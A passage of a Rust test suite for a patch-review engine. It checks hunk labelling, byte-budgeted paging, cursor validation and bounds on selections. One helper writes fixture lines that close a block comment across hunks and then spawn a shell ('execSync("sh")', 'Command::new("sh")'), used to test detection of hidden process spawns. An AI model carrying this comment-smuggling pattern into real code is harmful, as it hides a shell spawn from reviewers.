        for (h, hunk) in file.patch_twin.hunks.iter().enumerate() {
            let has = evidence.iter().any(|e| e.hunk == hunk.id);
            assert_eq!(has, !wanted[h].is_null(), "rank, hunk {h}");
        }
        // The outline, page by page.
        let (mut cursor, mut outlined, mut pages) = (None, Vec::new(), 0);
        for _ in 0..10_000 {
            let answer = outline(&r, &page(MIN_MAX_BYTES, cursor.clone())).unwrap();
            for entry in answer["files"].as_array().unwrap() {
                outlined.extend(entry["hunks"].as_array().unwrap().iter().cloned());
            }
            pages += 1;
            cursor = answer["next_cursor"].as_str().map(str::to_owned);
            if cursor.is_none() {
                break;
            }
        }
        assert!(pages > 4, "{pages} pages");
        let evidence_of = |units: &[Value]| -> Vec<Value> {
            units.iter().map(|u| u["evidence"].clone()).collect()
        };
        assert_eq!(evidence_of(&outlined), wanted, "outline by cursor");
        // The hunks by path, by address in reverse, and each address alone.
        let whole = page(MAX_MAX_BYTES, None);
        let by_path = hunks(&r, &Selection::Paths(vec!["src/x.rs".into()]), &whole).unwrap();
        let listed = by_path["hunks"].as_array().unwrap();
        assert_eq!(evidence_of(listed), wanted, "by path");
        let addresses: Vec<String> = listed
            .iter()
            .map(|u| u["address"].as_str().unwrap().to_owned())
            .collect();
        let reversed: Vec<String> = addresses.iter().rev().cloned().collect();
        let by_address = hunks(&r, &Selection::Addresses(reversed), &whole).unwrap();
        let mut answered = evidence_of(by_address["hunks"].as_array().unwrap());
        answered.reverse();
        assert_eq!(answered, wanted, "by address in reverse");
        for (h, address) in addresses.iter().enumerate() {
            let one = hunks(&r, &Selection::Addresses(vec![address.clone()]), &whole).unwrap();
            assert_eq!(one["hunks"][0]["evidence"], wanted[h], "hunk {h} alone");
        }
    }

    /// A creation of `path` (Rust, or JavaScript when `path` ends in `.js`) whose hunk `h` is
    /// exactly `sizes[h]` bytes of new side, each line counted with its end: a line that closes
    /// the comment the hunk before left open and then spawns a process, filler lines, and a
    /// line that opens a comment. In the reading of release 0.8.4 only the reading carried from
    /// hunk to hunk finds the spawn, in every hunk read together but the first; the readings of
    /// the integrity signals find it in every hunk but the first.
    fn sized_creation(path: &str, sizes: &[usize]) -> String {
        use std::fmt::Write as _;
        const LAST: &str = "let x = 1; /*";
        let first = if std::path::Path::new(path)
            .extension()
            .is_some_and(|ext| ext == "js")
        {
            "// */ execSync(\"sh\");"
        } else {
            "// */ std::process::Command::new(\"sh\");"
        };
        let mut text = format!("--- /dev/null\n+++ b/{path}\n");
        let mut at = 1;
        for &size in sizes {
            let mut lines = vec![first.to_owned()];
            let mut left = size - (first.len() + 1) - (LAST.len() + 1);
            while left > 0 {
                let line = left.min(301) - 1;
                lines.push(match line {
                    0 => String::new(),
                    1 => "x".to_owned(),
                    _ => format!("//{}", "a".repeat(line - 2)),
                });
                left -= line + 1;
            }
            lines.push(LAST.to_owned());
            let _ = writeln!(text, "@@ -0,0 +{at},{} @@", lines.len());
            for line in &lines {
                let _ = writeln!(text, "+{line}");
            }
            at += lines.len();
        }
        text
    }

    /// The carried reading one request may read in all, in bytes.
    const CARRIED_BOUND: usize = 256 * 1024;

    /// What `request` answers, and the bytes the reading carried from hunk to hunk read for it
    /// on this thread, by whatever readers it made; held at most [`CARRIED_BOUND`].
    fn carried_by<T>(request: impl FnOnce() -> T) -> (T, usize) {
        let before = deep_diff_forge_graph::carried_bytes_on_this_thread();
        let answer = request();
        let read = deep_diff_forge_graph::carried_bytes_on_this_thread() - before;
        assert!(read <= CARRIED_BOUND, "{read}");
        (answer, read)
    }

    /// A patch whose created files, Rust and JavaScript, share the carried reading, and the
    /// budget runs out in the middle of a file: two creations of 96 KiB (Rust, then
    /// JavaScript), one of 80 KiB (JavaScript) cut after its hunk 25, two more of 8 KiB left
    /// with nothing, a file that exists, and two small creations (Rust, then JavaScript) that
    /// fit in what is left (32 hunks at most a file, so that the rank lists every item). The
    /// budget crosses from Rust into JavaScript and from JavaScript into Rust. With the shares
    /// worked out here from the sizes: a file has the hunks that fit in what is left, and takes
    /// them, when they are two or more, whatever its language.
    fn shared_patch() -> (String, Vec<usize>) {
        let plan: [(&str, usize, usize); 8] = [
            ("src/a.rs", 32, 3072),
            ("src/b.js", 32, 3072),
            ("src/d.js", 32, 2560),
            ("src/e.rs", 4, 2048),
            ("src/f.js", 4, 2048),
            ("src/m.rs", 0, 0),
            ("src/g.rs", 3, 100),
            ("src/h.js", 4, 100),
        ];
        let mut text = String::new();
        let mut left = CARRIED_BOUND;
        let mut shares = Vec::new();
        for (path, hunks, size) in plan {
            if hunks == 0 {
                text.push_str("--- a/src/m.rs\n+++ b/src/m.rs\n@@ -1,1 +1,2 @@\n x\n+y\n");
                shares.push(0);
                continue;
            }
            text.push_str(&sized_creation(path, &[size].repeat(hunks)));
            let fit = (left / size).min(hunks);
            shares.push(if fit < 2 { 0 } else { fit });
            left -= if fit < 2 { 0 } else { fit * size };
        }
        assert_eq!(shares, [32, 32, 25, 0, 0, 0, 3, 4]);
        (text, shares)
    }

    /// Checks the labels of the hunks views list against the shares, and notes each hunk seen.
    struct Shared<'a> {
        files: &'a [ReviewFile],
        shares: Vec<usize>,
        seen: std::collections::HashSet<(usize, usize)>,
    }

    impl Shared<'_> {
        /// In the reading of release 0.8.4, a hunk read together, but the first of its file,
        /// has the spawn.
        fn released_label(&self, f: usize, h: usize) -> Value {
            if (1..self.shares[f]).contains(&h) {
                json!(["process_spawn"])
            } else {
                Value::Null
            }
        }

        /// Since the merge with the integrity signals, every hunk but the first of a file the
        /// patch creates has the spawn, whatever its share: their reading of a creation as one
        /// text has no bound, and a fragment is also read from inside a block comment. (Was
        /// [`Self::released_label`] in every view.)
        fn label(&self, f: usize, h: usize) -> Value {
            if self.files[f].status == deep_diff_forge_core::FileStatus::Added && h > 0 {
                json!(["process_spawn"])
            } else {
                Value::Null
            }
        }

        fn check(&mut self, what: &str, units: &[Value]) {
            for unit in units {
                let address = unit["address"].as_str().unwrap();
                let (f, h) = self
                    .files
                    .iter()
                    .enumerate()
                    .find_map(|(f, file)| {
                        let hunks = &file.patch_twin.hunks;
                        let h = hunks
                            .iter()
                            .position(|x| x.address(&file.path) == address)?;
                        Some((f, h))
                    })
                    .unwrap();
                assert_eq!(
                    unit["evidence"],
                    self.label(f, h),
                    "{what}: file {f} hunk {h}"
                );
                self.seen.insert((f, h));
            }
        }

        /// The outline's units, or the hunks', of `answer`.
        fn units(answer: &Value) -> Vec<Value> {
            match answer["files"].as_array() {
                Some(files) => files
                    .iter()
                    .flat_map(|entry| entry["hunks"].as_array().unwrap().iter().cloned())
                    .collect(),
                None => answer["hunks"].as_array().unwrap().clone(),
            }
        }

        /// Every page of a view, each a request held at the bound, checked; a cursor that comes
        /// again, or more pages than `MAX_PAGES`, fails the test instead of paging forever.
        fn pages(&mut self, what: &str, mut view: impl FnMut(Option<String>) -> Value) -> usize {
            let (mut cursor, mut pages) = (None, 0);
            let mut seen = std::collections::HashSet::new();
            loop {
                let (answer, _) = carried_by(|| view(cursor.take()));
                self.check(what, &Self::units(&answer));
                pages += 1;
                cursor = answer["next_cursor"].as_str().map(str::to_owned);
                let Some(next) = &cursor else {
                    return pages;
                };
                assert!(
                    seen.insert(next.clone()) && pages < MAX_PAGES,
                    "the pages of {what} did not end: next_cursor {next} after {pages} pages"
                );
            }
        }
    }

    /// The created files of a patch share one carried reading of 256 KiB ([`shared_patch`]).
    /// Every view gives every hunk the same labels: the rank, the outline whole and page by
    /// page, every hunk whole and page by page, the hunks by path in reverse, by address in
    /// reverse, shuffled, each alone, and the last hunk of each file. And each of those
    /// requests reads at most 256 KiB in the carried reading in all, counted on the thread
    /// whatever readers it makes; the outline and the listing of every hunk read it once, as
    /// the rank does.
    #[test]
    fn the_created_files_of_a_patch_share_one_bound_in_every_view() {
        let (text, wanted) = shared_patch();
        let r = review(&text);
        let files = r.files();
        let of_patch = deep_diff_forge_graph::CarriedShares::of(files);
        let got: Vec<usize> = (0..files.len())
            .map(|f| of_patch.read_together(f))
            .collect();
        assert_eq!(got, wanted);
        let mut shared = Shared {
            files,
            shares: wanted,
            seen: std::collections::HashSet::new(),
        };
        // The reading of release 0.8.4, each file with its share.
        for (f, file) in files.iter().enumerate() {
            let mut released = deep_diff_forge_graph::HunkLabels::in_patch(file, &of_patch, f, &[]);
            for h in 0..file.patch_twin.hunks.len() {
                let labels: Vec<&str> = released.of(h).iter().map(|s| s.label()).collect();
                let labels = if labels.is_empty() {
                    Value::Null
                } else {
                    json!(labels)
                };
                assert_eq!(
                    labels,
                    shared.released_label(f, h),
                    "the reading of 0.8.4: {f} {h}"
                );
            }
        }
        // The rank.
        let (ranked, once) = carried_by(|| deep_diff_forge_graph::rank(files));
        assert!(once > CARRIED_BOUND / 2, "{once}");
        for listed in &ranked {
            let f = files
                .iter()
                .position(|file| file.path == listed.path)
                .unwrap();
            for (h, hunk) in files[f].patch_twin.hunks.iter().enumerate() {
                let has = listed.evidence.iter().any(|e| e.hunk == hunk.id);
                assert_eq!(has, shared.label(f, h) != Value::Null, "rank: {f} {h}");
            }
        }
        // The outline and every hunk, whole (one reading, as the rank) and page by page.
        let whole = page(MAX_MAX_BYTES, None);
        let (answer, read) = carried_by(|| outline(&r, &whole).unwrap());
        assert_eq!(read, once, "the outline reads it once");
        shared.check("outline", &Shared::units(&answer));
        let pages = shared.pages("outline page", |c| outline(&r, &page(8192, c)).unwrap());
        assert!(pages > 2, "{pages} pages");
        let (all, read) = carried_by(|| hunks(&r, &Selection::All, &whole).unwrap());
        assert_eq!(read, once, "every hunk reads it once");
        shared.check("every hunk", &Shared::units(&all));
        let big = 256 * 1024;
        let pages = shared.pages("every hunk, a page", |c| {
            hunks(&r, &Selection::All, &page(big, c)).unwrap()
        });
        assert!(pages > 1, "{pages} pages");
        // By path, every path in reverse; by address in reverse, shuffled, each alone, and the
        // last hunk of each file.
        let paths: Vec<String> = files.iter().rev().map(|file| file.path.clone()).collect();
        let addresses: Vec<String> = Shared::units(&all)
            .iter()
            .map(|unit| unit["address"].as_str().unwrap().to_owned())
            .collect();
        let mut shuffled = addresses.clone();
        let mut seed = 0x2545_F491_4F6C_DD1D_u64;
        for i in (1..shuffled.len()).rev() {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            shuffled.swap(i, usize::try_from(seed % (i as u64 + 1)).unwrap());
        }
        let mut selections = vec![
            ("by path in reverse", Selection::Paths(paths)),
            (
                "in reverse",
                Selection::Addresses(addresses.iter().rev().cloned().collect()),
            ),
            ("shuffled", Selection::Addresses(shuffled)),
        ];
        let last_of_each = files
            .iter()
            .map(|file| file.patch_twin.hunks.last().unwrap().address(&file.path));
        selections.push((
            "the last of each file",
            Selection::Addresses(last_of_each.collect()),
        ));
        for address in &addresses {
            selections.push(("alone", Selection::Addresses(vec![address.clone()])));
        }
        for (what, selection) in &selections {
            let (answer, _) = carried_by(|| hunks(&r, selection, &whole).unwrap());
            shared.check(what, &Shared::units(&answer));
        }
        let total: usize = files.iter().map(|file| file.patch_twin.hunks.len()).sum();
        assert_eq!(shared.seen.len(), total);
    }

    /// Hunks by address come back in the order asked, verbatim; by path, every hunk of the file.
    /// Bug hunt 2026-10-28, H2-04: a view carries at most `SECTION_VIEW_BYTES` of a heading, cut at
    /// a character boundary and flagged, so one huge heading cannot blow every page's budget.
    #[test]
    fn a_long_heading_is_capped_in_views() {
        let pairs = (0..25).fold(String::new(), |mut p, i| {
            use std::fmt::Write as _;
            let _ = write!(p, "-o{i}\n+n{i}\n");
            p
        });
        let long = format!(
            "{}é{}",
            "S".repeat(SECTION_VIEW_BYTES - 1),
            "S".repeat(200_000)
        );
        let r = review(&format!(
            "--- a/x.rs\n+++ b/x.rs\n@@ -1,25 +1,25 @@ {long}\n{pairs}"
        ));
        let head = hunk_head(
            &r.files()[0].patch_twin.hunks[0],
            &[],
            &r.files()[0].patch_twin.hunks[0].address(&r.files()[0].path),
        );
        assert_eq!(head["section"], "S".repeat(SECTION_VIEW_BYTES - 1));
        assert_eq!(head["section_truncated"], true);
        for view in [
            outline(&r, &page(MIN_MAX_BYTES, None)).unwrap(),
            hunks(&r, &Selection::All, &page(MIN_MAX_BYTES, None)).unwrap(),
        ] {
            assert!(size(&view) <= MIN_MAX_BYTES, "{}", size(&view));
        }
        let exact = "S".repeat(SECTION_VIEW_BYTES);
        let r = review(&format!(
            "--- a/x.rs\n+++ b/x.rs\n@@ -1 +1 @@ {exact}\n-a\n+b\n"
        ));
        let head = hunk_head(
            &r.files()[0].patch_twin.hunks[0],
            &[],
            &r.files()[0].patch_twin.hunks[0].address(&r.files()[0].path),
        );
        assert_eq!(head["section"], exact);
        assert!(!head.contains_key("section_truncated"));
    }

    /// Bug hunt 2026-10-28, H2-05: a path names every section of it, and an address every hunk
    /// that has it, so neither half of a concatenated patch is unreachable.
    #[test]
    fn a_path_or_address_selects_every_match() {
        let one = "--- a/x.rs\n+++ b/x.rs\n@@ -1 +1 @@\n-a\n+b\n";
        let other = "--- a/x.rs\n+++ b/x.rs\n@@ -9,2 +9,2 @@\n-c\n+d\n ctx\n";
        let r = review(&format!("{one}{other}"));
        let by_path = hunks(&r, &Selection::Paths(vec!["x.rs".into()]), &Page::default()).unwrap();
        assert_eq!(by_path["selected_hunks"], 2);
        let r = review(&format!("{one}{one}"));
        let address = r.files()[0].patch_twin.hunks[0].address("x.rs");
        let by_address = hunks(&r, &Selection::Addresses(vec![address]), &Page::default()).unwrap();
        assert_eq!(by_address["selected_hunks"], 2);
        assert!(matches!(
            hunks(&r, &Selection::Paths(vec!["y.rs".into()]), &Page::default()),
            Err(ViewError::UnknownPath(_))
        ));
    }

    /// Bug hunt 2026-11-01: a name the selection repeats selects its hunks once, so the answer is
    /// the one the name alone gives and no selection holds more units than the review has hunks.
    /// Before, `paths` of one name 50,000 times over 4,000 hunks built 200 million units and the
    /// allocation failure aborted the daemon.
    #[test]
    fn a_repeated_name_selects_its_hunks_once() {
        let one = "--- a/x.rs\n+++ b/x.rs\n@@ -1 +1 @@\n-a\n+b\n";
        let other = "--- a/x.rs\n+++ b/x.rs\n@@ -9,2 +9,2 @@\n-c\n+d\n ctx\n";
        let r = review(&format!("{one}{other}{one}"));
        let total = 3;
        let address = r.files()[0].patch_twin.hunks[0].address("x.rs");
        for (alone, repeated) in [
            (
                Selection::Paths(vec!["x.rs".into()]),
                Selection::Paths(vec!["x.rs".into(); 50]),
            ),
            (
                Selection::Addresses(vec![address.clone()]),
                Selection::Addresses(vec![address.clone(); 50]),
            ),
        ] {
            let (units, _) = select(&Scans::of(r.files()), &repeated).unwrap();
            assert!(units.len() <= total, "{repeated:?}: {}", units.len());
            assert_eq!(
                hunks(&r, &repeated, &Page::default()).unwrap(),
                hunks(&r, &alone, &Page::default()).unwrap(),
                "{repeated:?}"
            );
        }
        // A repeat between other names keeps the order of first mention.
        let r = review(&patch());
        let picked = Selection::Paths(vec![
            "src/f2.rs".into(),
            "src/f0.rs".into(),
            "src/f2.rs".into(),
        ]);
        let (units, key) = select(&Scans::of(r.files()), &picked).unwrap();
        let files: Vec<usize> = units.iter().map(|&(f, _)| f).collect();
        assert_eq!(files, [2, 2, 2, 0, 0, 0]);
        assert_eq!(key, selection_key("p", &["src/f2.rs", "src/f0.rs"]));
        // The same holds for addresses: a repeat is dropped, the order of the rest kept.
        let f1 = r.files()[1].patch_twin.hunks[1].address("src/f1.rs");
        let f3 = r.files()[3].patch_twin.hunks[0].address("src/f3.rs");
        let picked = Selection::Addresses(vec![f3.clone(), f1.clone(), f3.clone()]);
        let (units, key) = select(&Scans::of(r.files()), &picked).unwrap();
        assert_eq!(units, [(3, 0), (1, 1)]);
        assert_eq!(key, selection_key("a", &[&f3, &f1]));
    }

    /// Bug hunt 2026-11-01: each hunk's address is computed once per selection, however many
    /// addresses it names. Before, every requested address hashed every hunk again, so 4,000
    /// addresses over 4,000 hunks took 18 s (measured, release build).
    #[test]
    fn each_hunk_address_is_computed_once_per_selection() {
        let r = review(&patch());
        let total: usize = r.files().iter().map(|f| f.patch_twin.hunks.len()).sum();
        let every: Vec<String> = r
            .files()
            .iter()
            .flat_map(|f| f.patch_twin.hunks.iter().map(|h| h.address(&f.path)))
            .collect();
        let wanted: Vec<String> = every
            .iter()
            .cycle()
            .take(every.len() * 20)
            .cloned()
            .collect();
        let calls = std::cell::Cell::new(0usize);
        let counting = |hunk: &PatchHunk, path: &str| {
            calls.set(calls.get() + 1);
            hunk.address(path)
        };
        let (units, _) = select_with(
            &Scans::of(r.files()),
            &Selection::Addresses(wanted),
            &counting,
        )
        .unwrap();
        assert_eq!(units.len(), total);
        assert_eq!(calls.get(), total);
    }

    /// Bug hunt 2026-11-01: the address table holds only the requested addresses a hunk has, so
    /// a one-address selection over many hunks keeps one entry. Before, it kept every hunk's
    /// address (here 18 entries; 300,000 on a 12.6 MB patch peaked 53 MB above a path selection).
    #[test]
    fn the_address_table_holds_only_requested_addresses() {
        let r = review(&patch());
        let address = |hunk: &PatchHunk, path: &str| hunk.address(path);
        let f2 = r.files()[2].patch_twin.hunks[1].address("src/f2.rs");
        let table = hunks_by_address(r.files(), &[f2.as_str(), "absent"], &address);
        assert_eq!(table.len(), 1);
        assert_eq!(table[f2.as_str()], [(2, 1)]);
        // Two identical sections of one path share an address; both are kept, in review order.
        let one = "--- a/x.rs\n+++ b/x.rs\n@@ -1 +1 @@\n-a\n+b\n";
        let r = review(&format!("{one}{one}"));
        let x = r.files()[0].patch_twin.hunks[0].address("x.rs");
        let table = hunks_by_address(r.files(), &[x.as_str()], &address);
        assert_eq!(table[x.as_str()], [(0, 0), (1, 0)]);
    }

    /// Bug hunt 2026-11-01: an unknown address or path is repeated in the error within
    /// `ECHO_BYTES`, with the count of bytes left out. Before, the whole name came back, three
    /// times its size for bidi characters (a 243 MB error line from an 81 MB request).
    #[test]
    fn an_unknown_name_is_repeated_within_a_bound() {
        let r = review(&patch());
        let huge = "\u{202e}".repeat(100_000);
        for selection in [
            Selection::Paths(vec![huge.clone()]),
            Selection::Addresses(vec![huge.clone()]),
        ] {
            let message = hunks(&r, &selection, &Page::default())
                .unwrap_err()
                .to_string();
            assert!(message.len() <= ECHO_BYTES + 64, "{}", message.len());
            assert!(
                message.ends_with("... [299616 bytes omitted]"),
                "{message:.80}"
            );
        }
        let short = hunks(
            &r,
            &Selection::Paths(vec!["no/such.rs".into()]),
            &Page::default(),
        );
        assert_eq!(
            short.unwrap_err().to_string(),
            "no file of this patch has the path no/such.rs"
        );
    }

    /// The fit loop returns the first answer that fits, shrinks in proportion while over, and
    /// stops at the minimum budget or the last attempt; an error passes straight through.
    #[test]
    fn fit_emitted_shrinks_until_the_emitted_answer_fits() {
        let calls = std::cell::RefCell::new(Vec::new());
        let doubled = |inner: usize| -> Result<Value, ()> {
            calls.borrow_mut().push(inner);
            Ok(json!(inner))
        };
        let twice = |v: &Value| usize::try_from(v.as_u64().unwrap()).unwrap() * 2;
        let fitted = fit_emitted(10_000, 1, MIN_MAX_BYTES, twice, doubled).unwrap();
        assert!(twice(&fitted) <= 10_000, "{fitted}");
        assert_eq!(calls.borrow()[0], 10_000);
        assert_eq!(calls.borrow().len(), 2, "{:?}", calls.borrow());
        // Exactly at the budget is a fit.
        calls.borrow_mut().clear();
        assert_eq!(
            fit_emitted(4000, 2, MIN_MAX_BYTES, twice, doubled).unwrap(),
            2000
        );
        assert_eq!(*calls.borrow(), [2000]);
        // Never below the minimum: an answer that cannot fit is returned at MIN_MAX_BYTES.
        let huge = |_: &Value| usize::MAX;
        calls.borrow_mut().clear();
        assert_eq!(
            fit_emitted(4096, 1, MIN_MAX_BYTES, huge, doubled).unwrap(),
            MIN_MAX_BYTES
        );
        assert_eq!(*calls.borrow(), [4096, MIN_MAX_BYTES]);
        // At most FIT_ATTEMPTS views, even when each shrink is the minimum quarter.
        let over = |_: &Value| MAX_MAX_BYTES;
        calls.borrow_mut().clear();
        let _ = fit_emitted(MAX_MAX_BYTES - 1, 1, MIN_MAX_BYTES, over, doubled);
        assert_eq!(calls.borrow().len(), FIT_ATTEMPTS);
        // A small overshoot still shrinks by a quarter each time, not by a byte.
        let seen = calls.borrow().clone();
        for pair in seen.windows(2) {
            assert_eq!(pair[1], pair[0] - pair[0] / 4, "{seen:?}");
        }
        let failing = |_: usize| -> Result<Value, &str> { Err("refused") };
        assert_eq!(
            fit_emitted(4096, 1, MIN_MAX_BYTES, twice, failing),
            Err("refused")
        );
    }

    #[test]
    fn hunks_by_address_and_by_path() {
        let review = review(&patch());
        let expected = all_lines(&review);
        let files = review.files();
        let a = files[3].patch_twin.hunks[2].address(&files[3].path);
        let b = files[0].patch_twin.hunks[0].address(&files[0].path);
        let answer = hunks(
            &review,
            &Selection::Addresses(vec![a.clone(), b.clone()]),
            &Page::default(),
        )
        .unwrap();
        let got: Vec<&str> = answer["hunks"]
            .as_array()
            .unwrap()
            .iter()
            .map(|h| h["address"].as_str().unwrap())
            .collect();
        assert_eq!(got, [a.as_str(), b.as_str()]);
        assert_eq!(answer["hunks"][0]["lines"], json!(expected[&a]));
        assert_eq!(
            (&answer["selected_hunks"], &answer["remaining_hunks"]),
            (&json!(2), &json!(0))
        );
        let first = hunks(&review, &Selection::All, &page(MIN_MAX_BYTES, None)).unwrap();
        let done = first["hunks"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|h| h["complete"] == true)
            .count();
        assert_eq!(first["selected_hunks"], json!(17));
        assert_eq!(first["remaining_hunks"], json!(17 - done));
        let by_path = hunks(
            &review,
            &Selection::Paths(vec!["src/f2.rs".into()]),
            &Page::default(),
        )
        .unwrap();
        assert_eq!(by_path["hunks"].as_array().unwrap().len(), 3);
        assert!(
            by_path["hunks"]
                .as_array()
                .unwrap()
                .iter()
                .all(|h| h["path"] == "src/f2.rs")
        );
    }

    /// A cursor belongs to one patch and one selection; a bad budget, address or path is refused.
    #[test]
    fn requests_that_do_not_fit_are_refused() {
        let first = review(&patch());
        let other = review("--- a/x\n+++ b/x\n@@ -1 +1 @@\n-a\n+b\n");
        let cursor =
            hunks(&first, &Selection::All, &page(MIN_MAX_BYTES, None)).unwrap()["next_cursor"]
                .as_str()
                .unwrap()
                .to_owned();
        let refused =
            |r: &SealedReview, s: &Selection, p: &Page| hunks(r, s, p).unwrap_err().to_string();
        assert!(
            refused(
                &other,
                &Selection::All,
                &page(MIN_MAX_BYTES, Some(cursor.clone()))
            )
            .contains("another patch")
        );
        assert!(
            refused(
                &first,
                &Selection::Paths(vec!["src/f0.rs".into()]),
                &page(MIN_MAX_BYTES, Some(cursor.clone()))
            )
            .contains("another selection")
        );
        assert!(
            refused(
                &first,
                &Selection::All,
                &page(MIN_MAX_BYTES, Some("x.y".into()))
            )
            .contains("four")
        );
        assert!(
            refused(&first, &Selection::All, &page(MIN_MAX_BYTES - 1, None)).contains("max_bytes")
        );
        assert!(
            refused(&first, &Selection::All, &page(MAX_MAX_BYTES + 1, None)).contains("max_bytes")
        );
        assert!(
            refused(
                &first,
                &Selection::Addresses(vec!["00".into()]),
                &Page::default()
            )
            .contains("address")
        );
        assert!(
            refused(
                &first,
                &Selection::Paths(vec!["nope.rs".into()]),
                &Page::default()
            )
            .contains("path")
        );
        assert!(
            outline(&other, &page(MIN_MAX_BYTES, Some(cursor)))
                .unwrap_err()
                .to_string()
                .contains("another patch")
        );
    }

    /// Bug hunt 2026-11-01: a cursor whose position is outside the selection is refused. Before,
    /// a position past the hunk's end answered that hunk as `complete: true` with no lines,
    /// `remaining_hunks: 0` and no `next_cursor`; one past the selection answered an empty page
    /// with nothing remaining; and `+0.05` was read as `0.5`.
    #[test]
    fn cursors_outside_the_selection_are_refused() {
        let text = "--- a/x\n+++ b/x\n@@ -1,2 +1,2 @@\n-a\n-b\n+c\n+d\n";
        let one = review(text);
        let at = |item: &str, inner: &str| {
            page(
                MIN_MAX_BYTES,
                Some(format!("{}.{item}.{inner}", bound_prefix(&one, false))),
            )
        };
        // Genuine positions: the start, and every line inside the one hunk.
        for inner in ["0", "1", "3"] {
            let answer = hunks(&one, &Selection::All, &at("0", inner)).unwrap();
            assert_eq!(
                answer["hunks"][0]["line_offset"],
                json!(inner.parse::<usize>().unwrap())
            );
        }
        for (item, inner) in [
            ("0", "4"),
            ("0", "99999"),
            ("1", "0"),
            ("7", "0"),
            ("+0", "1"),
            ("0", "+1"),
            ("0", "01"),
            ("00", "1"),
            ("0", ""),
            ("0", "-1"),
            ("0", "1e0"),
        ] {
            let err = hunks(&one, &Selection::All, &at(item, inner))
                .unwrap_err()
                .to_string();
            assert!(err.contains("invalid cursor"), "{item}.{inner}: {err}");
        }
        let outline_at = |item: &str, inner: &str| {
            outline(
                &one,
                &page(
                    MIN_MAX_BYTES,
                    Some(format!("{}.{item}.{inner}", bound_prefix(&one, true))),
                ),
            )
        };
        assert!(outline_at("0", "0").is_ok());
        for (item, inner) in [("0", "1"), ("0", "999"), ("1", "0")] {
            let err = outline_at(item, inner).unwrap_err().to_string();
            assert!(
                err.contains("outside the selection"),
                "{item}.{inner}: {err}"
            );
        }
    }

    /// An outline over files with no hunks (binary sections) mints cursors at hunk `0` of a
    /// file that has none; resuming them must still work, page after page.
    #[test]
    fn outline_cursors_at_a_file_without_hunks_resume() {
        use std::fmt::Write as _;
        let mut text = String::new();
        for i in 0..40 {
            let name = format!("assets/{}{i}.png", "p".repeat(60));
            let _ = writeln!(
                text,
                "diff --git a/{name} b/{name}\nindex 1111111..2222222 100644\nBinary files a/{name} and b/{name} differ"
            );
        }
        let review = review(&text);
        let (mut cursor, mut listed, mut pages) = (None, 0, 0);
        // Bounded, so a pager that never ends fails here rather than spinning.
        for _ in 0..10_000 {
            let answer = outline(&review, &page(MIN_MAX_BYTES, cursor.clone())).unwrap();
            listed += answer["files"].as_array().unwrap().len();
            pages += 1;
            cursor = answer["next_cursor"].as_str().map(str::to_owned);
            if cursor.is_none() {
                break;
            }
            assert!(cursor.as_deref().unwrap().ends_with(".0"), "{cursor:?}");
        }
        assert!(cursor.is_none(), "paging ended");
        assert_eq!(listed, 40);
        assert!(pages > 1, "the budget forces paging");
    }

    /// Bug hunt 2026-11-01: a page is budgeted by what its sinks write. `json_line_safe` turns
    /// each two-byte C1 character into a six-byte escape; before, the pager measured serde's raw
    /// text, so a page of C1-heavy lines was emitted over `max_bytes`.
    #[test]
    fn pages_of_escaped_text_fit_their_budget_as_emitted() {
        use std::fmt::Write as _;
        let mut text = String::from("--- a/x\n+++ b/x\n@@ -0,0 +1,200 @@\n");
        for _ in 0..200 {
            let _ = writeln!(text, "+{}", "\u{9b}".repeat(30));
        }
        let review = review(&text);
        let mut cursor = None;
        // Bounded, so a pager that never ends fails here rather than spinning.
        for _ in 0..10_000 {
            let answer = hunks(&review, &Selection::All, &page(8192, cursor.clone())).unwrap();
            let emitted = deep_diff_forge_core::json_line_safe(&answer.to_string()).len();
            assert!(emitted <= 8192, "{emitted} > 8192");
            cursor = answer["next_cursor"].as_str().map(str::to_owned);
            if cursor.is_none() {
                break;
            }
        }
        assert!(cursor.is_none(), "paging ended");
    }

    /// The first two fields of a cursor this engine mints for `review`'s outline (`outline`) or
    /// its listing of every hunk: the patch, then the selection key and the engine part.
    fn bound_prefix(review: &SealedReview, outline: bool) -> String {
        let files = review.files();
        let binding = if outline {
            outline_binding(files, &risk_order(&Scans::of(files)))
        } else {
            let (units, key) = select(&Scans::of(files), &Selection::All).unwrap();
            units_binding(files, &units, key)
        };
        format!(
            "{}.{}-{}",
            &review.seal().input_sha256[..16],
            binding.selection,
            binding.engine
        )
    }

    /// The refusal a view gives `cursor`, or what it served instead.
    fn refusal(answer: Result<Value, ViewError>) -> String {
        match answer {
            Err(e) => e.to_string(),
            Ok(v) => format!("served a page: next_cursor {}", v["next_cursor"]),
        }
    }

    /// KI-277: a cursor continues a listing only on an engine that lists the same items in the
    /// same order. A cursor minted for a listing in another order (another engine's risk order),
    /// with another engine part, or in the form releases up to 0.11.1 wrote (which binds no
    /// engine) is refused by name, and the message holds no byte of the cursor. Before, the
    /// published 0.10.0's cursor `2c92f7261aaa5d22.31867882.5.0` was read by 0.11.1: the outline
    /// then listed one file twice and another never, and its last page said it was the last.
    #[test]
    fn a_cursor_of_another_engine_is_refused_by_name() {
        let review = review(&patch());
        let files = review.files();
        let seal16 = &review.seal().input_sha256[..16];
        let engine_refusal = "invalid cursor: it belongs to another engine; ask for the first page again, without a cursor";
        let old_refusal = "invalid cursor: it belongs to another engine (a cursor of release 0.11.1 or earlier); ask for the first page again, without a cursor";
        let first = outline(&review, &page(MIN_MAX_BYTES, None)).unwrap();
        let next = first["next_cursor"].as_str().unwrap().to_owned();
        // The same engine continues.
        assert!(outline(&review, &page(MIN_MAX_BYTES, Some(next.clone()))).is_ok());
        let fields: Vec<&str> = next.split('.').collect();
        assert_eq!(fields.len(), 4, "{next}");
        assert_eq!(
            format!("{}.{}", fields[0], fields[1]),
            bound_prefix(&review, true)
        );
        // An engine that ranks two files the other way round mints the cursor of the same
        // position with another engine part: this engine refuses it.
        let mut order = risk_order(&Scans::of(files));
        assert_ne!(files[order[0].0].path, files[order[1].0].path);
        order.swap(0, 1);
        let other = outline_binding(files, &order);
        let (item, inner) = (fields[2].parse().unwrap(), fields[3].parse().unwrap());
        let theirs = cursor(review.seal(), &other, item, inner);
        assert_ne!(theirs, next);
        assert_eq!(
            refusal(outline(&review, &page(MIN_MAX_BYTES, Some(theirs)))),
            engine_refusal
        );
        // Any other engine part, on the outline and on every listing of hunks.
        let altered = format!(
            "{}.{}-{}.{}.{}",
            fields[0],
            selection_key("outline", &[]),
            "0".repeat(16),
            fields[2],
            fields[3]
        );
        assert_eq!(
            refusal(outline(&review, &page(MIN_MAX_BYTES, Some(altered)))),
            engine_refusal
        );
